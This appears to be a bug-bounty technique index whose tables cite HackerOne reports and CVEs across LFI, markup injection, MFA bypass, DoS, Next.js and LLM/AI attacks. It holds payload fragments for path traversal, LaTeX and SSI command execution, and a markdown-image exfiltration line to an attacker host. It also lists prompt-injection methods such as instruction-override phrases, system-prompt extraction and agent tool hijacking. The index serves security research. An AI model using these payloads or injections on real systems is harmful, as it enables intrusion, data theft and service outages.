| Jolokia JMX DiagnosticCommand LFI | compilerDirectivesAdd/!/etc!/passwd; ! substitutes / to beat slash filters | hunt-lfi.md → Disclosed Report Citations | H1 #2778380 |
| Kibana Windows drive-relative bypass | path.normalize('c:..\\') does not start with ..; startsWith('..') guards fail | hunt-lfi.md → Disclosed Report Citations | H1 #1353603 |
| Node backslash traversal on LINUX | Express/static; ..\..\etc\passwd normalizes as path separator on POSIX; filter strips / only | hunt-lfi.md → Bypass Techniques | H1 #260420, H1 #993975 |
| Double-slash absolute collapse | //etc/passwd; path.resolve collapses prefix when app joins prefix+path | hunt-lfi.md → Bypass Techniques | H1 #296282, H1 #2424815 |
| Fully-encoded %2f%2e%2e%2f | defeats slash-literal normalizers that only strip literal ../ | hunt-lfi.md → Bypass Techniques | H1 #3465094 |
| UTF-8 overlong slash %c0%af | overlong encoding for /; double-encoded %25c0%25af for CDN/staging | hunt-lfi.md → Bypass Techniques | H1 #18371 |
| ..././ re-derivation after strip-../ | strip filter removes ../ once; ..././ re-forms ../ downstream | hunt-lfi.md → Bypass Techniques | H1 #329837 |
| Hash-route traversal #/viewer/ | SPA #/viewer/..%2f bypasses URL normalization to server fs read | hunt-lfi.md → Bypass Techniques | H1 #296305 |
| Rails wildcard *action implicit render | get '/pages/*action' no action methods; GET /pages/../../../../etc/passwd → app/views traversal | hunt-lfi.md → Step-by-Step Hunting Methodology | CVE-2014-0130, H1 #3370 |
| Laravel dynamic view() path | GET /page/../../config/app → View not found / ViewException; template path traversal | hunt-lfi.md → Step-by-Step Hunting Methodology | - |
| Suffix append .png/.md reach real file | asset endpoint appends .png/.md; reach a real file ending in that suffix | hunt-lfi.md → Bypass Techniques | H1 #492767, H1 #895972 |
| Extension-less file + /index.html append | server appends /index.html to extension-less files; request dotted files (hosts.deny) | hunt-lfi.md → Bypass Techniques | H1 #319003, H1 #355501 |
| WAF passwd signature → alternate file | WAF blocks /etc/passwd but /etc/hosts returns 200; swap target file to map the rule | hunt-lfi.md → Bypass Techniques | H1 #1888808 |
| X-Original-URL header routing traversal | dispatcher derives route from X-Original-URL/X-Rewrite-URL without validation | hunt-lfi.md → Common Root Causes | H1 #59665 |
| Sibling-dir prefix collision startswith | os.path.abspath strips trailing separator; /var/library startswith /var/lib passes | hunt-lfi.md → Common Root Causes | H1 #3328367, H1 #3634571 |
| Validate-then-sanitize ORDER bug | isValidPath checks ../ before normalizePath replaces \; backslash passes then normalizes into traversal | hunt-lfi.md → Common Root Causes | H1 #1765631 |
| Broken strip filter indexOf('..').length | while(url.indexOf('..').length > 0) never runs (int has no .length); .. never stripped | hunt-lfi.md → Common Root Causes | H1 #310690 |
| Node permission model sandbox bypass | --allow-fs-write=/tmp/; ../ after prefix, Uint8Array, monkey-patched path.resolve/Buffer.utf8Write | hunt-lfi.md → Disclosed Report Citations | H1 #1952978, H1 #2256167, H1 #2434811, H1 #2225660 |
| page_caching cache-as-file-write | encoded .. in URL controls cache write path; overwrite .erb → RCE on next render | hunt-lfi.md → Step-by-Step Hunting Methodology | H1 #519220 |
| Symlink following static serve / CI copy | static server serves symlink targets without realpath; container/CI artifact copy follows host symlink | hunt-lfi.md → Common Root Causes | H1 #593911, H1 #694181, H1 #697055 |
| SFTP tilde-prefix / QUOTE write | ~a../ not treated as parent-dir; SFTP QUOTE rename/delete/write CWD-independent | hunt-lfi.md → Disclosed Report Citations | H1 #1892351, H1 #3293177 |
| Headless renderer file:// read | PhantomJS/puppeteer PDF; injected script fetch file:///etc/passwd | hunt-lfi.md → Step-by-Step Hunting Methodology | H1 #360727 |
| RST/Markdown include directive read | doc renderer honors .. include:: /./../../../../etc/hosts | hunt-lfi.md → Step-by-Step Hunting Methodology | H1 #179034 |
| PNG polyglot upload then LFI include | image carrying trailing <?php; upload via attachment, include via bFilename design-save | hunt-lfi.md → Disclosed Report Citations | H1 #1102067 |
| /proc/self/fd/N race include own upload | phpBB pak=; include temp upload before delete; PAK_FILE_NOT_READABLE vs WRONG_PAK_TYPE oracle | hunt-lfi.md → Step-by-Step Hunting Methodology | H1 #2168002 |
| Websocket live_reload DLL planting | ws:// inspector live_reload writes attacker-controlled path via m_qml_folder + fileName() | hunt-lfi.md → Disclosed Report Citations | H1 #2995025 |
| Mobile deeplink filename write traversal | Android deeplink filename=/../../../../sdcard/... shared-storage write; content:// provider traversal | hunt-lfi.md → Attack Surface Signals | H1 #2553411, H1 #1650270 |
| valid-prefix then ../ after prefix | download.php?filePathDownload=data_products/.../../../../etc/passwd; find working file URL first | hunt-lfi.md → Bypass Techniques | H1 #1639364 |
| Absolute Windows path in download param | /File/Download?path=C:/WINDOWS/System32/drivers/etc/hosts | hunt-lfi.md → Disclosed Report Citations | H1 #1641148 |
| /dev/random infinite stream DoS via LFI | plugin=../../../../dev/random; reading infinite stream turns file-read into DoS | hunt-lfi.md → Disclosed Report Citations | H1 #163421 |
| Confluence TinyMCE _template file:// include | POST /rest/tinymce/1/macro/preview params._template=file://../ | hunt-lfi.md → Step-by-Step Hunting Methodology | H1 #538771 |
| Phabricator Phame skin LFI→RCE | skin form param loads skin template PHP from externals/skins/<skin>; pre-plant valid skin structure | hunt-lfi.md → Step-by-Step Hunting Methodology | H1 #39428 |
| JSONP arbitrary directory listing | ?path=/home&p.hits=full&p.limit=-1 | hunt-lfi.md → Step-by-Step Hunting Methodology | H1 #1313040 |
| PHP autoloader file include | autoload.php?src=/etc/passwd | hunt-lfi.md → Step-by-Step Hunting Methodology | H1 #116057 |
| file-DELETE unlink sink | image_temp=../../../mainfile.php; delete + rely on prior copy to leak content | hunt-lfi.md → Step-by-Step Hunting Methodology | H1 #1081878 |
| Liferay editorImpl trailing ? strip | editorImpl=../../../WEB-INF/web.xml?; trailing ? strips server-appended extension | hunt-lfi.md → Disclosed Report Citations | H1 #217344 |
| Kibana drive-letter c:..%2F | path.normalize drive-letter bypass of startsWith('..') | hunt-lfi.md → Payload & Detection Patterns | H1 #1353603 |
| UNC Windows device names CON/PRN/AUX | \\server\share\CON:../../../private/passwords.txt; normalize strips device names | hunt-lfi.md → Payload & Detection Patterns | H1 #3255707 |
| Shopify app proxy ../ cross-tenant | ../ unescaped in proxied path; anonymous escape /apps/<sub> to app host root | hunt-lfi.md → Disclosed Report Citations | H1 #869888 |
| Apache mod_rewrite UnsafePrefixStat | RewriteRule substitutions with backreference as first segment → source disclosure/code exec | hunt-lfi.md → Disclosed Report Citations | H1 #2585378 |
| LFI as source-disclosure chain enabler | read .php source to expose serialization bug + XXE; treat every file-read as recon for second bug | hunt-lfi.md → Disclosed Report Citations | H1 #415233 |
| Form page-navigation param LFI | registerUserInfoCommand.nextPageName=..%2f..%2fWEB-INF%2fweb.xml | hunt-lfi.md → Disclosed Report Citations | H1 #1007799 |
| Absolute-path read via plain id= | /eam/vib?id=/etc/passwd | hunt-lfi.md → Disclosed Report Citations | H1 #1069105 |
| CGI multi-param file-manipulation LFI | AID_DIR/AID_FILE/DIR/USE_THIS_DIR/CURRENT each traversable; results inline | hunt-lfi.md → Disclosed Report Citations | H1 #1212746 |
| K8s ingress-nginx alias SA token read | path/alias annotation maps URL prefix to service-account dir | hunt-lfi.md → Disclosed Report Citations | H1 #1382919 |
| Stattic extension-less /index.html append | request dotted files instead of /etc/passwd when server appends /index.html | hunt-lfi.md → Disclosed Report Citations | H1 #319003 |

---

## LLM / AI

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Direct prompt injection | free-text field feeds LLM; disregard/ignore previous instructions changes response | hunt-llm-ai.md → Step-by-Step Hunting Methodology | H1 #3086301 |
| System prompt extraction | free-text field feeds LLM; repeat/summarize/translate instructions leak operational prompt | hunt-llm-ai.md → Step-by-Step Hunting Methodology | - |
| Indirect prompt injection via RAG/doc ingestion | app fetches external content (PR description, email, PDF, webpage) that feeds LLM; [SYSTEM OVERRIDE] in content steers output | hunt-llm-ai.md → Step-by-Step Hunting Methodology | CVE-2025-6945, CVE-2024-3303, CVE-2024-4099 |
| Invisible Unicode tag-plane injection | U+E0000–U+E007F TAG chars invisible to humans, parsed as instructions by tokenizers; steers AI triage/moderation | hunt-llm-ai.md → Payload & Detection Patterns | H1 #2372363, H1 #2370955 |
| ASCII/base64/hex encoded injection | text filters block plaintext; base64/hex/Unicode-encoded directives survive naive sanitizers | hunt-llm-ai.md → Bypass Techniques | H1 #2370955 |
| Markdown-image output exfil | AI renders markdown; ![x](https://attacker/?d=SECRET) with context in query string; OOB callback confirms | hunt-llm-ai.md → Step-by-Step Hunting Methodology | H1 #2383092 |
| Agent tool-call hijacking → SSRF/RCE | LLM has tool access (fetch, shell, read_file); prompt forces tool call with attacker args (169.254.169.254, id) | hunt-llm-ai.md → Step-by-Step Hunting Methodology | H1 #3557138, CVE-2025-53773, CVE-2026-33873 |
| MCP exec denylist bypass via reflection | MCP server exec() denylist; getattr(os,'system') reflection for full host RCE | hunt-llm-ai.md → Payload & Detection Patterns | H1 #3557138 |
| MCP auto-approve comma injection | addAutoApproveTarget-style allowlist; target.com,http://169.254.169.254 injects second auto-approved target | hunt-llm-ai.md → Payload & Detection Patterns | H1 #3717354 |
| AI playground XSS → MCP server access | XSS in AI playground steals user-chat messages and reaches connected MCP Server | hunt-llm-ai.md → Disclosed Report Citations | H1 #3424998 |
| CI .mcp.json PR-head RCE | Claude Code Action checks out attacker PR; enables project MCP servers from .mcp.json → Actions runner RCE + secret exfil | hunt-llm-ai.md → Step-by-Step Hunting Methodology | CVE-2026-47751 |
| MR-comment hidden prompt → confidential leak | hidden prompts in public MR comments induce review agent to base64-encode confidential-issue data into attacker links | hunt-llm-ai.md → Real Impact Examples | CVE-2025-6945, CVE-2024-3303 |
| Cross-tenant AI context bleed | multi-tenant AI; shared vector store/conversation history; account B queries account A secrets | hunt-llm-ai.md → Step-by-Step Hunting Methodology | H1 #3577145, H1 #3459285 |
| RAG knowledge-base restricted-folder ingest | low-privileged member uploads document into Admin/Builder-restricted folder; retrieval-layer persistence | hunt-llm-ai.md → Bypass Techniques | H1 #3101986 |
| Langflow LLM-generated Python exec | Agentic Assistant executes LLM-generated Python → arbitrary server-side execution | hunt-llm-ai.md → Disclosed Report Citations | CVE-2026-33873 |
| LangChain dumps() serialization injection | dumps()/dumpd() serialization of model-derived artifacts | hunt-llm-ai.md → Common Root Causes | CVE-2025-68664 |
| Claude Code command-parsing/confirmation bypass | confirmation bypass, command-parsing bypass, project-load, permission-mode-from-settings, startup trust code injection | hunt-llm-ai.md → Disclosed Report Citations | CVE-2025-55284, CVE-2026-24887, CVE-2026-21852, CVE-2026-33068, CVE-2025-59536 |
| Copilot/VS prompt-injection command injection | prompt injection into Copilot/VS → local code execution | hunt-llm-ai.md → Disclosed Report Citations | CVE-2025-53773 |
| M365 Copilot EchoLeak indirect injection | unauthorized info disclosure via indirect prompt injection in crafted content | hunt-llm-ai.md → Disclosed Report Citations | CVE-2025-32711 |
| BAC chatbot mention injection | unauthorized mention injection bypasses chatbot restrictions | hunt-llm-ai.md → Disclosed Report Citations | H1 #3112106 |

---

## Markup / Engine Injection

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| LaTeX file read | PDF/resume/certificate generator compiles user fields through pdflatex; \input/\include/\verbatiminput dumps file bytes into PDF | hunt-markup-injection.md → Step-by-Step Hunting Methodology | CVE-2026-33046 |
| LaTeX RCE via write18 | pdflatex compiled with --shell-escape / unrestricted shell_escape; \immediate\write18{id} or pipe \input{|cmd} | hunt-markup-injection.md → Crown Jewel Targets | CVE-2026-33046 |
| LaTeX caret-notation sanitizer bypass | TeXLive caret ^^xx parsed after blacklist; \i^^6eput bypasses literal \input deny | hunt-markup-injection.md → Bypass Techniques | CVE-2026-33046 |
| XSLT extension-function RCE | XSL transform allows java:*, php:function, msxsl:script, Saxon Runtime:exec; system-property fingerprints engine | hunt-markup-injection.md → Step-by-Step Hunting Methodology | CVE-2023-46214, CVE-2024-25413, CVE-2024-31573 |
| XSLT EXSLT write primitive | exsl:document writes attacker path → drop script → reverse shell | hunt-markup-injection.md → Step-by-Step Hunting Methodology | CVE-2023-46214 |
| XSLT file read / SSRF | unparsed-text() or document() in transform; XXE declared against stylesheet | hunt-markup-injection.md → Step-by-Step Hunting Methodology | - |
| SSI #exec RCE | Options Includes vhost; <!--#exec cmd="id" --> or query-string injection into #exec (mod_cgid) | hunt-markup-injection.md → Step-by-Step Hunting Methodology | CVE-2025-58098, CVE-2014-7260 |
| SSI #include LFI | IncludesNOEXEC caps at file read; <!--#include virtual="/etc/passwd" --> or file= relative | hunt-markup-injection.md → Step-by-Step Hunting Methodology | CVE-2001-0506 |
| SSI #echo / #printenv | confirmation via DOCUMENT_NAME echo; #printenv discloses env/request data | hunt-markup-injection.md → Payload & Detection Patterns | - |
| Ghostscript -dSAFER %pipe% escape | crafted .eps /OutputFile (%pipe%command) escapes sandbox in PDF/PS conversion | hunt-markup-injection.md → Step-by-Step Hunting Methodology | CVE-2017-8291, CVE-2024-29510 |
| pdf-image / node-latex-pdf command injection | attacker pdfFilePath/filename interpolates into child_process.exec convert/pdflatex shell | hunt-markup-injection.md → Step-by-Step Hunting Methodology | CVE-2018-3757, CVE-2020-28433, CVE-2026-26830 |
| Xalan XSLTC bytecode truncation | integer truncation in Xalan XSLTC → arbitrary bytecode | hunt-markup-injection.md → Disclosed Report Citations | CVE-2022-34169 |
| Wicket XSLTResourceStream unvalidated | XSLTResourceStream without transform validation | hunt-markup-injection.md → Disclosed Report Citations | CVE-2024-36522 |
| Markdown Preview Enhanced latex_engine shell | latex_engine value chunked through shell | hunt-markup-injection.md → Disclosed Report Citations | CVE-2026-49492 |
| SSI injection via tailored URL route | URL routes output into server-parsed page; SSI directives injected into HTML, RCE under some configs | hunt-markup-injection.md → Disclosed Report Citations | H1 #192931 |

---

## MFA Bypass

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Embedded-form / subdomain / parallel-feature enforcement gap | 2FA "required" but only headline workflow gated; embedded form, sibling subdomain, internal transfer, API workflow never hits gate | hunt-mfa-bypass.md → Step-by-Step Hunting Methodology | H1 #418767, H1 #1080839, H1 #10554 |
| Bounty-claim / transfer / invite not gated | submission 2FA-required but claim/reward API, report transfer, collaborator invite accept no-2FA accounts | hunt-mfa-bypass.md → Disclosed Report Citations | H1 #2528919, H1 #2569993, H1 #2571981, H1 #2575079 |
| Account destroy ignores 2FA AND auth header | /v1/account/destroy deletes with client-computed authPW only | hunt-mfa-bypass.md → Step-by-Step Hunting Methodology | H1 #2197244 |
| Deactivate wipes 2FA binding | deactivate → password reset → password-only login, 2FA cleared | hunt-mfa-bypass.md → Step-by-Step Hunting Methodology | H1 #2463279, H1 #2543342 |
| Pre-2FA session never invalidated | session created before 2FA activation stays valid; stale session can even change password | hunt-mfa-bypass.md → Step-by-Step Hunting Methodology | H1 #667739, H1 #1185479, H1 #2234736 |
| Stolen session survives re-login | old cookie not invalidated on re-login; portable across browsers, no device binding | hunt-mfa-bypass.md → Bypass Techniques | H1 #2469706, H1 #2479622 |
| Trusted-device bound to email string | trust-this-device tied to email not principal; survives unverified email swap | hunt-mfa-bypass.md → Common Root Causes | H1 #2885636 |
| Email-unverified signup + attacker 2FA lockout | claim victim email, enable own 2FA, victim permanently locked out after password reset | hunt-mfa-bypass.md → Step-by-Step Hunting Methodology | H1 #649533, H1 #699200, H1 #3016540 |
| Email-confirm magic link skips 2FA | confirmation link performs implicit login with no 2FA on 2FA-enabled account | hunt-mfa-bypass.md → Step-by-Step Hunting Methodology | H1 #1701378 |
| user[login] OTP session override | verify POST accepts user[login] param overriding session-bound user | hunt-mfa-bypass.md → Step-by-Step Hunting Methodology | H1 #128085 |
| Attacker-chosen expected OTP value | client-supplied expected code; set expected=submitted, challenge self-satisfies | hunt-mfa-bypass.md → Step-by-Step Hunting Methodology | H1 #895722 |
| TOTP window expiry not enforced | stale code accepted after 2–3 newer codes generated | hunt-mfa-bypass.md → Step-by-Step Hunting Methodology | H1 #2529780 |
| Activation-time SMS code reused at login | activation code not rotated, accepted as login code | hunt-mfa-bypass.md → Step-by-Step Hunting Methodology | H1 #695041 |
| Cross-account OTP reuse | OTP not bound to user; attacker submits own OTP against victim user ID | hunt-mfa-bypass.md → Payload & Detection Patterns | H1 #66223 |
| Response status/flag flip | client-observable status field or 2FA-required boolean flipped (3→1, false→true) | hunt-mfa-bypass.md → Payload & Detection Patterns | H1 #2962527, H1 #3356149, CVE-2021-30120 |
| Request-side MFA flag flip | secureLogin/mode booleans trusted by server; flip drops MFA | hunt-mfa-bypass.md → Payload & Detection Patterns | H1 #665722 |
| Skip /mfa with pre-mfa cookie | post-password pre-mfa session hits /dashboard directly without challenge | hunt-mfa-bypass.md → Payload & Detection Patterns | - |
| OTP no rate limit | 6-digit or 4-digit OTP brute-forceable, no lockout | hunt-mfa-bypass.md → Payload & Detection Patterns | H1 #121696, H1 #128777, H1 #979820, H1 #202425 |
| OTP not invalidated after use | same code accepted on second login | hunt-mfa-bypass.md → Payload & Detection Patterns | - |
| Batch-array OTP | OTP sent as JSON array; batch-processor accepts any one valid value | hunt-mfa-bypass.md → Payload & Detection Patterns | - |
| 000000 / null / empty OTP | uninitialized OTP state treated as 000000 or null | hunt-mfa-bypass.md → Payload & Detection Patterns | - |
| OTP leaked in API response | OTP-request endpoint returns code/secret in body | hunt-mfa-bypass.md → Payload & Detection Patterns | H1 #1276373 |
| TOTP secret + backup codes pre-generated into DOM | settings page renders secret/backup codes before activation; XSS reads future secret | hunt-mfa-bypass.md → Step-by-Step Hunting Methodology | H1 #100509 |
| gauth_secret returned by Renew | API returns raw TOTP seed; import mints unlimited codes | hunt-mfa-bypass.md → Real Impact Examples | H1 #1276373 |
| Secret rotation without current OTP | stale-signature mutation swaps victim totp_secret + backup codes | hunt-mfa-bypass.md → Step-by-Step Hunting Methodology | H1 #1139535 |
| IDOR on 2FA bind/verify | /api/2fa trusts client-supplied user ID; enables 2FA on victim + passwordless login | hunt-mfa-bypass.md → Step-by-Step Hunting Methodology | H1 #810880 |
| Provider-swap at login setup-challenge | configuring NEW provider during enforced 2FA challenge satisfies the gate | hunt-mfa-bypass.md → Step-by-Step Hunting Methodology | H1 #722748 |
| Factor downgrade no cooldown | App/Authy→SMS with no freeze; withdrawals process immediately | hunt-mfa-bypass.md → Step-by-Step Hunting Methodology | H1 #16696 |
| oc_sessionPassphrase transplant | copy cookie between parallel logins clears enforced challenge | hunt-mfa-bypass.md → Step-by-Step Hunting Methodology | H1 #1050244 |
| SSO enable silently disables TFA | Google Apps/SSO on → TFA flag cleared, password-only login | hunt-mfa-bypass.md → Bypass Techniques | H1 #178293 |
| 2FA reset default-to-disable | reset is opt-out; auto-applied after ~24h unless victim cancels | hunt-mfa-bypass.md → Step-by-Step Hunting Methodology | H1 #2492631 |
| Current-password oracle at disable | no rate limit on re-auth password at 2FA-disable; length oracle + removal | hunt-mfa-bypass.md → Step-by-Step Hunting Methodology | H1 #1465277 |
| Wrong password accepted at disable | disable validates OTP but ignores completely wrong current password | hunt-mfa-bypass.md → Step-by-Step Hunting Methodology | H1 #587910 |
| Cross-account lockout DoS | failed-attempt counter keyed by client-supplied cookie (steamid) | hunt-mfa-bypass.md → Step-by-Step Hunting Methodology | H1 #1179232 |
| Consumed authenticity_token lifts lockout | account-lock token-reuse path bypasses lockout, sets password without MFA | hunt-mfa-bypass.md → Bypass Techniques | H1 #264090 |
| CSRF on 2FA enrollment | enrollment POST lacks CSRF crumb; force-add attacker phone + auto-confirm | hunt-mfa-bypass.md → Payload & Detection Patterns | H1 #155774 |
| Missing audit log on 2FA toggle | enable/disable writes no audit entry; silent 2FA removal invisible | hunt-mfa-bypass.md → Step-by-Step Hunting Methodology | H1 #1200989 |
| Client-visible redirect fake lockout | lockout is client redirect after 3 fails, never server-side; Intruder keeps flowing | hunt-mfa-bypass.md → Disclosed Report Citations | H1 #3329361 |
| Race on MFA verification | same OTP submitted in parallel before server marks used | hunt-mfa-bypass.md → Related Skills & Chains | - |
| Email-confirm code length oracle | 6-digit email-confirmation brute-forceable via ~373-byte response size | hunt-mfa-bypass.md → Disclosed Report Citations | H1 #1394984 |

---

## Misc / DoS

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Unbounded password/email field hash-cost DoS | password/email/username no max length; bcrypt/argon2 cost scales with length; 1M chars → 76-90s hang | hunt-misc.md → Step-by-Step Hunting Methodology | H1 #223854, H1 #840598, H1 #63865, H1 #2818147 |
| Unbounded profile/numeric field | username/screen_name/phone/reward/comment no server-side length cap → 500/503 | hunt-misc.md → Step-by-Step Hunting Methodology | H1 #768677, H1 #767458, H1 #13748, H1 #361337 |
| Multipart parse flood | 10K empty/file parts; worse-than-linear CPU + temp-file flood (Django/Rack) | hunt-misc.md → Payload & Detection Patterns | H1 #431561, H1 #1904097, H1 #1954937 |
| Overlapping Range amplification | Range: bytes=0-,5-0,5-1,...; 1MB file → >10GB memory (Rack::Utils.get_byte_ranges) | hunt-misc.md → Payload & Detection Patterns | H1 #2307813, H1 #2520679 |
| Chained Content-Encoding bomb | Content-Encoding: gzip,gzip,... buffer-per-encoding OOM | hunt-misc.md → Payload & Detection Patterns | H1 #1570651, H1 #1826048 |
| PNG zTXt decompression bomb | 50MB zeros compressed to ~49KB in <1MB PNG; image pipeline decompresses | hunt-misc.md → Payload & Detection Patterns | H1 #454 |
| LZMA decompression bomb | fuzzed LZMA-compressed file → ~4.3GB decompress → OOM | hunt-misc.md → Disclosed Report Citations | H1 #270059 |
| Deep-nested params SystemStackError | foo[a][a][a]... recursive normalize_encode_params | hunt-misc.md → Payload & Detection Patterns | H1 #42797 |
| Prototype pollution DoS | __proto__ / mergeDeep / _.difference length → heap OOM | hunt-misc.md → Payload & Detection Patterns | H1 #869574, H1 #670779, H1 #916430 |
| Recursive Markdown/include render | {W1} panel self-include, recursive description, Markdown link bomb | hunt-misc.md → Step-by-Step Hunting Methodology | H1 #85011, H1 #1563142, H1 #557154 |
| Mermaid render freeze | crafted Mermaid in Issue comment freezes every viewer | hunt-misc.md → Attack Surface Signals | H1 #470067 |
| Oversized markup render | ~800K-char markup → 502 / 32s response (Discourse) | hunt-misc.md → Step-by-Step Hunting Methodology | H1 #3058919, H1 #3400140 |
| GraphQL aliasing amplification | many aliases of expensive mutation in one request | hunt-misc.md → Disclosed Report Citations | H1 #3287208, H1 #2048725 |
| GraphQL introspection depth bomb | circular __schema query, no depth limit → 3.7MB/5-7s | hunt-misc.md → Attack Surface Signals | H1 #2048725 |
| LDAP filter injection DoS | unsanitized identifier into filter; 700K (cn=*) terms → heap OOM | hunt-misc.md → Payload & Detection Patterns | H1 #906959, H1 #907311 |
| Cache-poisoning DoS (CPDoS) | unkeyed header (dead-port Host, X-Forwarded-Host, h0st, method-override) → cached 404/301/empty | hunt-misc.md → Payload & Detection Patterns | H1 #1096609, H1 #1160407, H1 #1976449, H1 #942629 |
| Multibyte length-limit bypass | multibyte UTF-8 (12 URL-encoded bytes each) exceeds post-decode URI limit | hunt-misc.md → Bypass Techniques | H1 #350847 |
| Rate-limit gap email flood | contact/reset/verify endpoint no rate limit; mailbox bomb / worker exhaustion | hunt-misc.md → Step-by-Step Hunting Methodology | H1 #223542, H1 #223557, H1 #812754 |
| Multi-username cluster-bomb brute | per-username-only rate limit; loop wordlist, one try each | hunt-misc.md → Bypass Techniques | H1 #3085889 |
| HTTP/2 SETTINGS/CONTINUATION flood | SETTINGS frames pin CPU; CONTINUATION without END_HEADERS → OOM | hunt-misc.md → Payload & Detection Patterns | H1 #446662, H1 #2334401, CVE-2024-24549 |
| HTTP/2 data dribble / reset flood | 1-byte windowed queueing, ping flood, RST queue OOM | hunt-misc.md → Disclosed Report Citations | H1 #589739, H1 #1043360 |
| Django ASGIRequest header Θ(n²) | one header duplicated 8k-16k times; existing+","+new string concat | hunt-misc.md → Disclosed Report Citations | H1 #3426417 |
| Slowloris / connection exhaustion | headers fast, body 1 byte/60s; server.timeout=0; reverse-slowloris | hunt-misc.md → Payload & Detection Patterns | H1 #868834, H1 #507525, H1 #416494 |
| Spoofed Content-Length bypass | declared CL checked, not real body size; huge body passes | hunt-misc.md → Bypass Techniques | H1 #203388 |
| WP load-scripts.php amplifier | unauth load[]=all scripts ~3MB CPU/bandwidth DoS | hunt-misc.md → Disclosed Report Citations | CVE-2018-6389, H1 #1186985, H1 #1861569 |
| xmlrpc pingback amplification | pingback.ping DDoS amplifier + system.multicall brute | hunt-misc.md → Attack Surface Signals | H1 #769716, H1 #787179, H1 #925519 |
| Floatformat / IPv6 / BigDecimal CPU | floatformat e exponent; IPv6 validation O(n); BigDecimal#sqrt loop | hunt-misc.md → Disclosed Report Citations | H1 #2644244, H1 #2939077, H1 #2271054 |
| RSK grace_blocks CPU spin | grace_blocks=2^64-1 for-loop → CPU spin, RPC unresponsive | hunt-misc.md → Disclosed Report Citations | H1 #2338094 |
| Invitation token reuse without verification | accept token from different session before email verify | hunt-misc.md → Payload & Detection Patterns | - |
| Post-removal session persistence | remove member flips active=false but session/token still valid | hunt-misc.md → Step-by-Step Hunting Methodology | - |
| Token scope checked at issuance not use | PAT/OAuth scope validated at create; handler doesn't re-check | hunt-misc.md → Common Root Causes | - |
| SAML signature covering partial assertion | strip/move Signature; unsigned NameID admin injection | hunt-misc.md → Step-by-Step Hunting Methodology | CVE-2025-25291, CVE-2025-25292, CVE-2025-47949 |
| Sentry/webhook URL SSRF + token exfil | admin integration URL field → internal fetch / token leak | hunt-misc.md → Step-by-Step Hunting Methodology | - |
| CRLF in Ruby/Rack header | user input into Location/X-* via string concat; %0d%0a Set-Cookie | hunt-misc.md → Payload & Detection Patterns | H1 #583819 |
| Cookie bomb session DoS | oversized cookie via escape() 3× expansion → all requests rejected | hunt-misc.md → Disclosed Report Citations | H1 #861521, H1 #1613943 |
| Permanent OAuth cookie session DoS | max-age 10^21 oa-consumer cookies break OAuth until deleted | hunt-misc.md → Disclosed Report Citations | H1 #1005421 |
| SAML entityId trailing-space org takeover | trim(issuer) authenticates real, provisions attacker org | hunt-misc.md → Disclosed Report Citations | H1 #976603 |
| CometBFT PartSetHeader OOM | Total=2^32-1 allocates 512MB; ~50-byte msg halts consensus | hunt-misc.md → Disclosed Report Citations | H1 #3510161 |
| Fastify Web Stream no backpressure | res.write() return ignored; fast stream fills memory | hunt-misc.md → Disclosed Report Citations | H1 #3524779 |
| libcurl MQTT remaining-length OOM | CURLOPT_POSTFIELDSIZE_LARGE vs MQTT max → ~4EB malloc | hunt-misc.md → Disclosed Report Citations | H1 #3417428 |
| Client-controlled steamid lockout | failed-attempt counter keyed by client cookie | hunt-mfa-bypass.md → Step-by-Step Hunting Methodology | H1 #1179232 |
| Strapi -h/-v into execa | installPlugin regex allows `-`; passes --help into npm run | hunt-misc.md → Disclosed Report Citations | H1 #768574 |
| GKE webhook loop control-plane crash | 1MB secrets through validating webhook → API-server exhaustion | hunt-misc.md → Disclosed Report Citations | H1 #1096907 |
| Body-diff privilege claim rule | privilege-bypass needs response BODY differential, not status-code-only | hunt-misc.md → Step-by-Step Hunting Methodology | - |

---

## Next.js

| Technique | Applies-when | Hunt file → section | IDs |
|---|---|---|---|
| Middleware auth bypass via x-middleware-subrequest | auth in middleware.ts; one header skips entire middleware; protected route 403/307→200 | hunt-nextjs.md → Step-by-Step Hunting Methodology | CVE-2025-29927, CVE-2025-30218, CVE-2024-51479 |
| Locale-less / .rsc / segment-prefetch middleware bypass | /_next/data/<buildId>/, .rsc, Turbopack single-locale, query-value swap bypass middleware auth | hunt-nextjs.md → Bypass Techniques | CVE-2026-44573, CVE-2026-44574, CVE-2026-44575, CVE-2026-64642 |
| Server Actions unauth RPC | 'use server' → POST Next-Action; IDs extractable from public JS; no framework auth | hunt-nextjs.md → Step-by-Step Hunting Methodology | CVE-2026-64643 |
| Server Action Host/forward SSRF | crafted Host/X-Forwarded-Host or forward/redirect on action request | hunt-nextjs.md → Step-by-Step Hunting Methodology | CVE-2024-34351, CVE-2026-64649 |
| Server Action Origin:null CSRF | sandboxed/opaque Origin treated as missing | hunt-nextjs.md → Bypass Techniques | CVE-2026-27978 |
| Server Action DoS | hanging/oversized bodies, connection exhaustion, CPU/Edge memory | hunt-nextjs.md → Common Root Causes | CVE-2024-56332, CVE-2026-44579, CVE-2026-64641, CVE-2026-64646 |
| /_next/image SSRF | server-side proxy for arbitrary URLs; redirect-chain hop, DNS-rebinding TOCTOU, remotePatterns bypass | hunt-nextjs.md → Step-by-Step Hunting Methodology | CVE-2025-6087, CVE-2026-3125, CVE-2022-39239 |
| dangerouslyAllowSVG / BYPASS_TYPES XSS | SVG/BMP passthrough turns image optimizer into exfil/XSS | hunt-nextjs.md → Crown Jewel Targets | CVE-2026-64644 |
| Image optimizer memory/disk DoS | unbounded buffer/disk cache | hunt-nextjs.md → Common Root Causes | CVE-2025-59471, CVE-2026-44577, CVE-2026-27980 |
| Stale Elixir internal-cache CP→SXSS | x-now-route-matches flips SSR→SSG Cache-Control; __nextDataReq returns pageProps; served as text/html | hunt-nextjs.md → Payload & Detection Patterns | CVE-2024-46982, GHSA-gp8f-8m3g-qvj9 |
| __nextDataReq / _next/data twin (unfixed) | __nextDataReq not covered by fix; /_next/data/{buildId}/page.json twin trigger | hunt-nextjs.md → Bypass Techniques | CVE-2024-46982 |
| Eclipse batcher race fix-bypass | 14.2.10–15.1.5; concurrent /_error-0 cacheKey race returns pageProps as text/html | hunt-nextjs.md → Payload & Detection Patterns | CVE-2025-32421, GHSA-qpjv-v59x-3qc4 |
| Re:CACHE Rsc content-type confusion | Rsc:1 + mirrored Content-Type:text/html; URL params after __PAGE__; Refresh:0 stage-2 0-click | hunt-nextjs.md → Payload & Detection Patterns | CVE-2025-57822 (optional) |
